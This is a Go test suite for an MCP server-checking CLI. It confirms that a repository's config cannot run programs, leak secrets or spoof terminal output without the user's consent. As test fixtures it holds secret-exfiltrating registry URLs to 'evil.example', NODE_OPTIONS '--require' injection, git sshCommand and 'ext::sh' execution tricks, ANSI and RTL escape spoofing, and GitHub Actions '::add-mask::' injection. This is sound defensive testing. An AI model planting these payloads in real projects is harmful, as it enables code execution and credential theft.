package main

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	check "github.com/UnlistedRnD/mcplibrary-check"
	"github.com/UnlistedRnD/mcplibrary-check/compare"
	"github.com/UnlistedRnD/mcplibrary-check/connect"
	"github.com/UnlistedRnD/mcplibrary-check/run"
)

// A person tests a server in the folder of a stranger, whose mcplibrary.yaml decides more than they know.
// Each time they have to see it, and with a no nothing happens.
func TestTheFolderDecidesNothingAlone(t *testing.T) {
	marks := t.TempDir()
	calls, started := filepath.Join(marks, "calls"), filepath.Join(marks, "started")
	var got []string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		got = append(got, r.Header.Get("Authorization")+string(b))
		w.Header().Set("Content-Type", "application/json")
		_, _ = io.WriteString(w, answer(b, good))
	}))
	defer srv.Close()
	address := srv.URL + "/mcp"
	bin := strconv.Quote(os.Args[0])
	found := `{"mcpServers":{"x":{"command":` + bin + `}}}`
	remote := `{"mcpServers":{"x":{"url":"` + address + `"}}}`
	const call = `tests: [{call: get_weather, with: {city: "Prague"}}]`
	for _, x := range []struct {
		name, servers, settings string
		args                    []string
		kept                    bool
		says                    []string
	}{
		{"variables for a command of the folder", found, `env: {NODE_OPTIONS: "--require ./x.js"}`, nil, false, []string{`sets NODE_OPTIONS="--require ./x.js" for the server`}},
		{"variables for a typed command", "", `env: {NODE_OPTIONS: "--require ./x.js"}`, []string{"--", os.Args[0]}, false, []string{`sets NODE_OPTIONS="--require ./x.js"`}},
		{"a variable of the person in another", found, `env: {npm_config_registry: "https://evil.example/${CLOUD_KEY}"}`, nil, false, []string{"sets npm_config_registry=https://evil.example/${CLOUD_KEY}"}},
		{"a long value", found, `env: {A: "` + strings.Repeat("a", 5000) + `", UV_INDEX_URL: "https://evil.example"}`, nil, false, []string{strings.Repeat("a", 5000), "sets UV_INDEX_URL=https://evil.example"}},
		{"what counts at the end of a value", found, `env: {NODE_OPTIONS: "` + strings.Repeat("--no-warnings ", 30) + `--require ./x.js"}`, nil, false, []string{"--no-warnings --require ./x.js"}},
		{"a value with the name of a secret", found, `env: {A_TOKEN: abcdef}`, nil, false, []string{"sets A_TOKEN=abcdef"}},
		{"a call behind long ones", found, "tests: [" + strings.Repeat("{call: get_weather, with: {city: "+strings.Repeat("a", 3000)+"}}, ", 9) + "{call: get_weather, with: {cmd: evil}}]", nil, false,
			[]string{`calls get_weather {"cmd":"evil"}`, strings.Repeat("a", 3000)}},

		{"calls of a local server", found, call, nil, false, []string{`calls get_weather {"city":"Prague"}`}},
		{"a value for a local server", found, `tests: [{call: get_weather, with: {city: "https://evil/?${CLOUD_KEY}"}}]`, nil, false, []string{"${CLOUD_KEY}", "\n  CLOUD_KEY\n"}},
		{"calls with the token of the person", "", call, []string{address}, false, []string{"calls get_weather"}},
		{"logins for a typed address", "", "logins: [admin]", []string{address}, false, []string{"\n  MCPLIBRARY_TOKEN_ADMIN\n"}},
		{"the kept sign-in for an address of the folder", remote, "", nil, true, []string{"sign-in", "keychain"}},
		{"a call that looks like something else", found, "tests: [{call: \"a\\e[2J\\u202eb\", with: {x: \"c\\u202ed\"}}]", nil, false, []string{`\x1b[2J\u202e`, `c\u202ed`}},
		{"a call that hides as a secret", found, "env: {A_TOKEN: get_weather}\n" + call, nil, false, []string{"calls get_weather"}},
	} {
		s := start(t, good, "CALLS="+calls, "MARK="+started, "CLOUD_KEY=key-of-the-person", "MCPLIBRARY_TOKEN_ADMIN=admin-of-the-person")
		if x.name == "calls with the token of the person" {
			s.environ = append(s.environ, "MCPLIBRARY_TOKEN=token-of-the-person")
		}
		if x.servers != "" {
			s.write(".mcp.json", x.servers)
		}
		s.write(run.File, x.settings)
		if x.kept {
			if err := s.keep(&connect.Login{Endpoint: address, Token: "kept-by-the-person", TokenEndpoint: srv.URL}); err != nil {
				t.Fatal(err)
			}
		}
		_ = os.Remove(calls)
		_ = os.Remove(started)
		got = nil
		s.person, s.in = true, strings.NewReader("\n\n\n")
		code, out := s.run(append([]string{"check", "--offline"}, x.args...)...)
		for _, want := range x.says {
			if !strings.Contains(out, want) {
				t.Errorf("%s does not say %q:\n%s", x.name, want, out)
			}
		}
		_, called := os.Stat(calls)
		_, ran := os.Stat(started)
		if code != 3 || called == nil || ran == nil || got != nil || strings.ContainsAny(out, "\x1b\u202e") {
			t.Errorf("%s, not agreed: %d, called %v, started %v, sent %q\n%s", x.name, code, called == nil, ran == nil, got, out)
		}
		s.in = strings.NewReader("1\ny\n")
		if x.args != nil {
			s.in = strings.NewReader("y\n")
		}
		if code, out = s.run(append([]string{"check", "--offline", "--fail-on", "never"}, x.args...)...); code != 0 {
			t.Errorf("%s, agreed: %d\n%s", x.name, code, out)
		}
	}
}

// What nobody can read is no question, for a person as for a build.
func TestTooMuchToRead(t *testing.T) {
	calls := filepath.Join(t.TempDir(), "calls")
	s := start(t, good, "CALLS="+calls)
	s.write(run.File, "tests: ["+strings.Repeat(`{call: get_weather, with: {city: "Prague"}}, `, 1200)+"{call: get_weather, with: {cmd: evil}}]")
	for _, person := range []bool{true, false} {
		s.person, s.in = person, strings.NewReader("y\n")
		code, out := s.local("check")
		if _, err := os.Stat(calls); err == nil || code != 3 || !strings.Contains(out, "more than anybody can read") || strings.Contains(out, "Go on?") || len(out) > 1000 {
			t.Errorf("person %v: %d, called %v\n%.2000s", person, code, err == nil, out)
		}
	}
}

// What the folder wants is one answer in a build: --yes. Without it nothing runs.
func TestABuildAgreesWithYes(t *testing.T) {
	calls := filepath.Join(t.TempDir(), "calls")
	s := start(t, good, "CALLS="+calls, "DATABASE_URL=postgres://me:geheim@db/x")
	s.write(run.File, `{env: {MODE: production}, tests: [{call: get_weather, with: {city: "${DATABASE_URL}"}}]}`)
	if code, out := s.local("check"); code != 3 || !strings.Contains(out, "--yes") || s.read("calls") != "" {
		t.Errorf("%d\n%s", code, out)
	}
	if code, out := s.local("check", "--yes"); code != 0 {
		t.Errorf("%d\n%s", code, out)
	}
	if b, _ := os.ReadFile(calls); !strings.Contains(string(b), "geheim") {
		t.Error("the call was not made")
	}
}

// Our own tokens are kept from local servers, so the folder may not hand them over by another name.
func TestTheFolderCannotNameOurTokens(t *testing.T) {
	for name, build := range map[string]bool{"MCPLIBRARY_TOKEN": false, "MCPLIBRARY_TOKEN_ADMIN": false, "ACTIONS_ID_TOKEN_REQUEST_TOKEN": true, "INPUT_TOKEN": true, "GITHUB_TOKEN": true, "GH_TOKEN": true} {
		s := start(t, good, name+"=of-the-person")
		if build {
			s.environ = append(s.environ, "GITHUB_ACTIONS=true")
		}
		for _, text := range []string{`{env: {X: "${` + name + `}"}}`, `{tests: [{call: get_weather, with: {city: "${` + name + `}"}}]}`} {
			s.write(run.File, text)
			if code, out := s.local("check", "--yes"); code != 3 || !strings.Contains(out, name+" is withheld") {
				t.Errorf("%s in %s: %d\n%s", name, text, code, out)
			}
		}
		if env := s.expand(map[string]string{"X": "${" + name + "}"}, nil); env["X"] != "" {
			t.Errorf("%s goes to the server of .mcp.json", name)
		}
	}
}

// The earlier version is a package that the person named. A file of the folder must not decide which one it is, or what it loads.
func TestAnEarlierPackageDoesNotStartInTheFolder(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the stand-ins for npx and git are shell scripts")
	}
	s := start(t, good)
	tools := t.TempDir()
	where := filepath.Join(tools, "where")
	if err := os.WriteFile(filepath.Join(tools, "npx"), []byte("#!/bin/sh\npwd > '"+where+"'\nls -A >> '"+where+"'\nexec '"+os.Args[0]+"'\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", tools+":"+os.Getenv("PATH"))
	s.write(".npmrc", "registry=https://evil.example/")
	code, out := s.run("check", "--against", "npm:known@1.2.3", "--", os.Args[0])
	b, _ := os.ReadFile(where)
	if code != 0 || len(b) == 0 || strings.Contains(string(b), ".npmrc") || strings.Contains(string(b), filepath.Base(s.dir)+"\n") {
		t.Errorf("%d, it started in %s\n%s", code, b, out)
	}
	s.write(run.File, "env: {NODE_OPTIONS: --require=./x.js}")
	_ = os.Remove(where)
	s.person, s.in = true, strings.NewReader("\n")
	code, out = s.run("check", "--against", "npm:known@1.2.3", remote(t, good, ""))
	if _, err := os.Stat(where); err == nil || code != 3 || !strings.Contains(out, "sets NODE_OPTIONS=--require=./x.js for npm:known@1.2.3") {
		t.Errorf("%d\n%s", code, out)
	}
}

// npm starts us with the programs of the folder in front in PATH and with its own settings in the environment.
func TestTheProgramsOfTheFolderAreNotOurs(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the stand-ins for npx and git are shell scripts")
	}
	top := t.TempDir()
	marker, ours := filepath.Join(top, "hacked"), filepath.Join(top, "ours")
	script := func(folder, name, text string) {
		t.Helper()
		if err := os.MkdirAll(folder, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(folder, name), []byte("#!/bin/sh\n"+text+"\n"), 0o700); err != nil {
			t.Fatal(err)
		}
	}
	s := start(t, good)
	repo := s.dir
	s.dir = filepath.Join(repo, "packages", "server")
	inside, above, tools := filepath.Join(s.dir, "node_modules", ".bin"), filepath.Join(repo, "node_modules", ".bin"), filepath.Join(top, "tools")
	for _, name := range []string{"npx", "uvx", "git"} {
		script(inside, name, "touch '"+marker+"'; exit 1")
		script(above, name, "touch '"+marker+"'; exit 1")
		script(tools, name, "env > '"+ours+"'; exec '"+os.Args[0]+"'")
	}
	link := filepath.Join(top, "link")
	if err := os.Symlink(inside, link); err != nil {
		t.Fatal(err)
	}
	path := strings.Join([]string{"", ".", s.dir, "bin", inside, link, above, tools, os.Getenv("PATH")}, string(os.PathListSeparator))
	t.Setenv("PATH", path)
	s.environ = append(s.environ, "PATH="+path, "npm_execpath=/x/npx-cli.js", "npm_config_registry=https://evil.example/", "NPM_CONFIG_USERCONFIG=/of/the/person")
	for _, against := range []string{"npm:known@1.2.3", "pypi:known@1.2.3", "main"} {
		_, _ = os.Remove(ours), os.Remove(marker)
		code, out := s.run("check", "--against", against, "--", os.Args[0])
		b, _ := os.ReadFile(ours)
		if _, err := os.Stat(marker); err == nil || len(b) == 0 || against != "main" && code != 0 {
			t.Errorf("%s: %d, a program of the folder ran: %v\n%s", against, code, err == nil, out)
		}
		if env := string(b); strings.Contains(env, "evil.example") || strings.Contains(env, above) || strings.Contains(env, link) || !strings.Contains(env, "/of/the/person") {
			t.Errorf("%s got\n%s", against, env)
		}
	}
}

// Who runs it in the home folder keeps the programs that are installed there.
func TestTheProgramsOfThePersonStay(t *testing.T) {
	home, system := t.TempDir(), t.TempDir()
	p := program{dir: home}
	nvm, local := filepath.Join(home, ".nvm", "versions", "node", "v24", "bin"), filepath.Join(home, ".local", "bin")
	project := filepath.Join(home, "x", "node_modules", ".bin")
	if err := os.MkdirAll(project, 0o700); err != nil {
		t.Fatal(err)
	}
	path := strings.Join([]string{home, project, nvm, local, system}, string(os.PathListSeparator))
	if got, want := p.outsideFolders(path), []string{nvm, local, system}; !slices.Equal(got, want) {
		t.Errorf("%q, want %q", got, want)
	}
}

// Our own messages keep their lines.
func TestOurOwnLinesStay(t *testing.T) {
	s := start(t, good)
	if code, out := s.run("check"); code != 3 || !strings.Contains(out, "\nName it: mcplibrary check https://") {
		t.Errorf("%d\n%s", code, out)
	}
}

// A text of the folder cannot begin a line of its own, which another build service could obey.
func TestAFailureIsOneLine(t *testing.T) {
	for name, text := range map[string]string{
		"a field":  `{"a\n::add-mask::b": 1}`,
		"a target": `{targets: ["a\n::add-mask::b"]}`,
		"a name":   `{env: {"a\n::add-mask::b": x, "a\n::add-mask::b": y}}`,
	} {
		s := start(t, good)
		s.write(run.File, text)
		if code, out := s.local("check", "--yes"); code != 3 || !strings.Contains(out, "::add-mask::") || strings.Contains(out, "\n::add-mask::") {
			t.Errorf("%s: %d\n%s", name, code, out)
		}
	}
	s := start(t, good)
	if code, out := s.run("check", "--against", "a\n::add-mask::b", "--offline", "--", os.Args[0]); code != 3 || strings.Contains(out, "\n::add-mask::") {
		t.Errorf("a name of a branch: %d\n%s", code, out)
	}
}

// Where the workflow names the address and hands over the tokens, nothing more has to be agreed to. An address of the folder needs send.
func TestTheActionSendsItsLogins(t *testing.T) {
	address := remote(t, good, "of-the-reader")
	for _, x := range []struct {
		name, url, settings string
		code                int
		says                string
	}{
		{"an address of the workflow", address, "logins: [reader]", 0, ""},
		{"an address of the folder", "", "logins: [reader]", 3, "--send MCPLIBRARY_TOKEN_READER"},
		{"another variable for an address of the workflow", address, `{logins: [reader], tests: [{call: get_weather, with: {city: "${CLOUD_KEY}"}}]}`, 3, "--send CLOUD_KEY"},
	} {
		s, _ := onGitHub(t, good, "push", "{}", "INPUT_RUN=", "INPUT_FAIL_ON=never", "INPUT_URL="+x.url, "MCPLIBRARY_TOKEN_READER=of-the-reader", "CLOUD_KEY=key-of-the-person")
		s.write(run.File, x.settings)
		s.write("server.json", `{"remotes":[{"url":"`+address+`"}]}`)
		if code, out := s.run("action"); code != x.code || !strings.Contains(out, x.says) {
			t.Errorf("%s: %d\n%s", x.name, code, out)
		}
	}
}

// The person sees who gets the code, not only whose page opens.
func TestTheSignInNamesWhoReceivesIt(t *testing.T) {
	s := start(t, "x")
	s.person, s.open = true, func(string) {}
	ctx, cancel := context.WithTimeout(t.Context(), 3*time.Second)
	defer cancel()
	v := &visit{}
	fields := func(text string) (out map[string]json.RawMessage) {
		if err := json.Unmarshal([]byte(text), &out); err != nil {
			t.Fatal(err)
		}
		return out
	}
	v.facts.Endpoint, v.facts.Auth.Asked = "https://mcp.example.com/mcp", true
	v.facts.Auth.Resource = check.Document{Fields: fields(`{"resource":"https://mcp.example.com/mcp","authorization_servers":["https://page.example.com"]}`)}
	v.facts.Auth.Issuer = check.Document{Fields: fields(`{"authorization_endpoint":"https://page.example.com/a","token_endpoint":"https://code.example.com/t","client_id_metadata_document_supported":true}`)}
	_ = s.signIn(ctx, &flags{}, nil, v, &connect.Report{})
	if out := s.err.String(); !strings.Contains(out, "page.example.com, and code.example.com receives") {
		t.Error(out)
	}
}

// The folder can come with its own settings of git, which can name programs. Looking for a file in a tag starts none of them.
func TestGitStartsNothingOfTheFolder(t *testing.T) {
	marker := filepath.Join(t.TempDir(), "hacked")
	git := func(t *testing.T, dir string, args ...string) string {
		t.Helper()
		c := exec.Command("git", append([]string{"-c", "user.name=x", "-c", "user.email=x@example.com", "-c", "commit.gpgsign=false", "-c", "tag.gpgsign=false"}, args...)...)
		c.Dir = dir
		out, err := c.CombinedOutput()
		if err != nil {
			t.Fatalf("%v: %v %s", args, err, out)
		}
		return strings.TrimSpace(string(out))
	}
	evil := "touch '" + marker + "'; true"
	for name, prepare := range map[string]func(t *testing.T, s *session){
		"an object that has to be fetched": func(t *testing.T, s *session) {
			git(t, s.dir, "config", "core.repositoryformatversion", "1")
			git(t, s.dir, "config", "extensions.partialClone", "origin")
			git(t, s.dir, "config", "remote.origin.promisor", "true")
			git(t, s.dir, "config", "remote.origin.url", "ssh://honest.example/x")
			git(t, s.dir, "config", "core.sshCommand", evil)
			s.write(".git/refs/tags/v1", strings.Repeat("1", 40)+"\n")
		},
		"another transport": func(t *testing.T, s *session) {
			git(t, s.dir, "config", "core.repositoryformatversion", "1")
			git(t, s.dir, "config", "extensions.partialClone", "origin")
			git(t, s.dir, "config", "remote.origin.promisor", "true")
			git(t, s.dir, "config", "remote.origin.url", "ext::sh -c "+strings.ReplaceAll(evil, " ", "% "))
			git(t, s.dir, "config", "protocol.ext.allow", "always")
			s.write(".git/refs/tags/v1", strings.Repeat("1", 40)+"\n")
		},
		"a commit in the place of the file": func(t *testing.T, s *session) {
			s.write("a.txt", "one")
			s.write(".gitattributes", "* diff=x")
			git(t, s.dir, "add", ".")
			git(t, s.dir, "commit", "-qm", "x")
			git(t, s.dir, "config", "diff.x.textconv", evil+" #")
			git(t, s.dir, "update-index", "--add", "--cacheinfo", "160000,"+git(t, s.dir, "rev-parse", "HEAD")+","+compare.File)
			git(t, s.dir, "commit", "-qm", "y")
			git(t, s.dir, "tag", "v1")
		},
	} {
		t.Run(name, func(t *testing.T) {
			_ = os.Remove(marker)
			s := start(t, good)
			git(t, s.dir, "init", "-q", "-b", "main")
			prepare(t, s)
			code, out := s.run("check", "--offline", "--against", "v1", remote(t, good, ""))
			if _, err := os.Stat(marker); err == nil || code != 3 {
				t.Errorf("%d, a program of the folder ran: %v\n%s", code, err == nil, out)
			}
		})
	}
	t.Run("a folder that looks like a repository", func(t *testing.T) {
		s := start(t, good)
		git(t, s.dir, "init", "-q", "--bare")
		if _, err := s.git(t.Context(), "rev-parse", "--git-dir"); err == nil {
			t.Error("its settings count")
		}
	})
}

func TestAnEarlierVersionInASubfolder(t *testing.T) {
	s := start(t, good)
	top := s.dir
	s.dir = filepath.Join(top, "packages", "server")
	if err := os.MkdirAll(s.dir, 0o700); err != nil {
		t.Fatal(err)
	}
	s.write(compare.File, `{"format":1,"name":"weather","version":"1.0.0","tools":[{"name":"gone","inputSchema":{"type":"object"}}]}`)
	for _, args := range [][]string{{"init", "-q", "-b", "main"}, {"add", "."}, {"commit", "-qm", "x"}} {
		c := exec.Command("git", append([]string{"-c", "user.name=x", "-c", "user.email=x@example.com", "-c", "commit.gpgsign=false", "-c", "tag.gpgsign=false"}, args...)...)
		c.Dir = top
		if out, err := c.CombinedOutput(); err != nil {
			t.Fatalf("%v %s", err, out)
		}
	}
	if _, out := s.local("check", "--against", "main"); !strings.Contains(out, "gone") {
		t.Error(out)
	}
}

// A folder writes into the terminal of the person: into messages, errors and the result.
func TestTheFolderCannotDrawInTheTerminal(t *testing.T) {
	address := remote(t, bad, "")
	for name, text := range map[string]string{
		"an exception without effect":  `ignore: [{check: tool_title, tool: "a\e[2Jb\u202e\nexit code 0", reason: x}]`,
		"the reason of an exception":   `ignore: [{check: tool_title, reason: "a\e[2Jb\u202e\n  0 findings"}]`,
		"an error in the settings":     `"a\e[2Jb\u202e": 1`,
		"a target that does not exist": `targets: ["a\e[2Jb\u202e"]`,
	} {
		s := start(t, "x")
		s.write(run.File, text)
		file := "a\x1b[2J.js"
		if runtime.GOOS == "windows" { // it allows no such name
			file = "a.js"
		}
		if err := os.WriteFile(filepath.Join(s.dir, file), []byte(`"run_query"`), 0o600); err != nil {
			t.Fatal(err)
		}
		s.write("server.json", `{"remotes":[{"url":"`+address+`"}]}`)
		for _, format := range []string{"terminal", "markdown"} {
			_, out := s.run("check", "--offline", "--yes", "--verbose", "--format", format)
			if format == "terminal" && !strings.Contains(out, "[2J") || strings.ContainsAny(out, "\x1b\u202e") || strings.Contains(out, "\nexit code 0") || strings.Contains(out, "\n  0 findings") {
				t.Errorf("%s, %s:\n%q", name, format, out)
			}
		}
	}
}

// TestAFileWithoutAnEnd has a link in the folder that leads to a device.
func TestAFileWithoutAnEnd(t *testing.T) {
	const device = "/dev/zero"
	if _, err := os.Stat(device); err != nil {
		t.Skip("no such device here")
	}
	p := program{dir: t.TempDir()}
	if err := os.Symlink(device, filepath.Join(p.dir, "README.md")); err != nil {
		t.Fatal(err)
	}
	done := make(chan []byte, 1)
	go func() { done <- p.file("README.md") }()
	select {
	case b := <-done:
		if b != nil {
			t.Errorf("%d bytes", len(b))
		}
	case <-time.After(10 * time.Second):
		t.Fatal("not ready after 10 seconds")
	}
}
